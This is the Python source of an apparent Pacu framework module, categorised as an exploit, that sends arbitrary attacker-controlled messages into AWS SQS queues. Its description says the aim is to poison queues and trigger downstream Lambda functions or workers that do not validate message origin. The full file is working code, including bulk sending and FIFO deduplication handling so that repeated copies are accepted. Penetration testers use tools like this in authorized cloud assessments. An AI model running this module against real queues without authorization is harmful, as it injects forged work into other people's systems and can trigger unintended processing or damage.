#!/usr/bin/env python3
import argparse

from botocore.exceptions import ClientError

from pacu.core.lib import strip_lines
from pacu import Main

module_info = {
    "name": "sqs__send_message",
    "author": "Prince Aikins Baidoo (@PrinceAikinsBaidoo)",
    "category": "EXPLOIT",
    "one_liner": "Sends attacker-controlled messages into one or more SQS queues",
    "description": strip_lines(
        """
        This module sends arbitrary messages into one or more Simple Queue Service (SQS) queues.
        It is useful for poisoning a queue or triggering downstream consumers (for example Lambda
        functions or worker fleets) that process messages without validating their origin. Target
        queues are supplied explicitly by URL; the region is derived from each queue URL. FIFO
        queues (ending in .fifo) require a message group id, and a deduplication id unless the
        queue has content-based deduplication enabled.
        """
    ),
    "services": ["SQS"],
    "prerequisite_modules": [],
    "external_dependencies": [],
    "arguments_to_autocomplete": [
        "--queue-urls",
        "--message",
        "--message-file",
        "--count",
        "--delay-seconds",
        "--message-group-id",
        "--message-deduplication-id",
    ],
}

parser = argparse.ArgumentParser(add_help=False, description=module_info["description"])

parser.add_argument(
    "--queue-urls",
    required=True,
    default=None,
    help=strip_lines(
        """
        Comma separated list of target queue URLs, for example
        https://sqs.us-east-1.amazonaws.com/123456789012/my-queue. The region is parsed from
        each URL.
        """
    ),
)
parser.add_argument(
    "--message",
    required=False,
    default=None,
    help="The message body to send. Required unless --message-file is supplied.",
)
parser.add_argument(
    "--message-file",
    required=False,
    default=None,
    help="Path to a file whose contents are used as the message body (takes precedence over --message).",
)
parser.add_argument(
    "--count",
    required=False,
    default=1,
    type=int,
    help="Number of copies of the message to send to each queue (default: 1).",
)
parser.add_argument(
    "--delay-seconds",
    required=False,
    default=None,
    type=int,
    help="Optional delivery delay in seconds (0-900). Not valid for FIFO queues.",
)
parser.add_argument(
    "--message-group-id",
    required=False,
    default=None,
    help="MessageGroupId, required when sending to a FIFO queue.",
)
parser.add_argument(
    "--message-deduplication-id",
    required=False,
    default=None,
    help=strip_lines(
        """
        MessageDeduplicationId for a FIFO queue. Required for FIFO queues that do not have
        content-based deduplication enabled. When sending multiple copies to a FIFO queue, an
        index suffix is appended so each copy is accepted.
        """
    ),
)


def region_from_queue_url(url):
    """Parse the AWS region from a standard SQS queue URL.

    Returns the region string, or None if it cannot be determined.
    """
    if not url or not isinstance(url, str):
        return None
    url = url.strip()
    marker = "://"
    if marker not in url:
        return None
    host = url.split(marker, 1)[1].split("/", 1)[0]
    # Expected host: sqs.<region>.amazonaws.com
    parts = host.split(".")
    if len(parts) >= 3 and parts[0] == "sqs":
        return parts[1]
    return None


def is_fifo_queue(url):
    return isinstance(url, str) and url.strip().endswith(".fifo")


def build_send_kwargs(url, body, group_id, dedup_id, delay_seconds, copy_index=0):
    """Build kwargs for SQS send_message for a single queue.

    Returns (kwargs, error). When error is not None the message should not be
    sent and the error explains why.
    """
    kwargs = {"QueueUrl": url, "MessageBody": body}

    if is_fifo_queue(url):
        if not group_id:
            return None, "FIFO queue requires --message-group-id"
        kwargs["MessageGroupId"] = group_id
        if dedup_id:
            # Keep copies distinct so each is accepted by the dedup window.
            kwargs["MessageDeduplicationId"] = (
                dedup_id if copy_index == 0 else "{}-{}".format(dedup_id, copy_index)
            )
        if delay_seconds is not None:
            return None, "DelaySeconds is not supported on FIFO queues"
    else:
        if delay_seconds is not None:
            kwargs["DelaySeconds"] = delay_seconds

    return kwargs, None


def main(args, pacu_main: "Main"):
    args = parser.parse_args(args)
    print = pacu_main.print

    # Resolve the message body.
    body = None
    if args.message_file:
        try:
            with open(args.message_file, "r") as fh:
                body = fh.read()
        except OSError as error:
            print("  Could not read --message-file: {}".format(error))
            return None
    elif args.message is not None:
        body = args.message

    if body is None:
        print("  --message or --message-file is required")
        return None

    if args.count < 1:
        print("  --count must be at least 1")
        return None

    queue_urls = [u.strip() for u in args.queue_urls.split(",") if u.strip()]
    if not queue_urls:
        print("  No valid queue URLs supplied")
        return None

    data = {"MessageIds": [], "Sent": 0, "Failed": 0, "Queues": {}}

    for url in queue_urls:
        region = region_from_queue_url(url)
        if region is None:
            print("  Skipping queue (could not parse region from URL): {}".format(url))
            data["Failed"] += 1
            data["Queues"][url] = {"sent": 0, "error": "could not parse region"}
            continue

        client = pacu_main.get_boto3_client("sqs", region)
        queue_sent = 0
        queue_error = None

        print("Targeting {} ({})...".format(url, region))
        for i in range(args.count):
            kwargs, error = build_send_kwargs(
                url,
                body,
                args.message_group_id,
                args.message_deduplication_id,
                args.delay_seconds,
                copy_index=i,
            )
            if error:
                print("  {}".format(error))
                queue_error = error
                break
            try:
                response = client.send_message(**kwargs)
                message_id = response.get("MessageId")
                data["MessageIds"].append(message_id)
                data["Sent"] += 1
                queue_sent += 1
                print("  Sent message {}/{}: {}".format(i + 1, args.count, message_id))
            except ClientError as error:
                queue_error = str(error)
                print("  Failed to send to {}: {}".format(url, error))
                data["Failed"] += 1
                break

        data["Queues"][url] = {"sent": queue_sent, "error": queue_error}

    return data


def summary(data, pacu_main):
    if not data:
        return "No messages were sent."
    queue_count = len(data.get("Queues", {}))
    return "Sent {} message(s) across {} queue(s); {} send attempt(s) failed.".format(
        data.get("Sent", 0), queue_count, data.get("Failed", 0)
    )
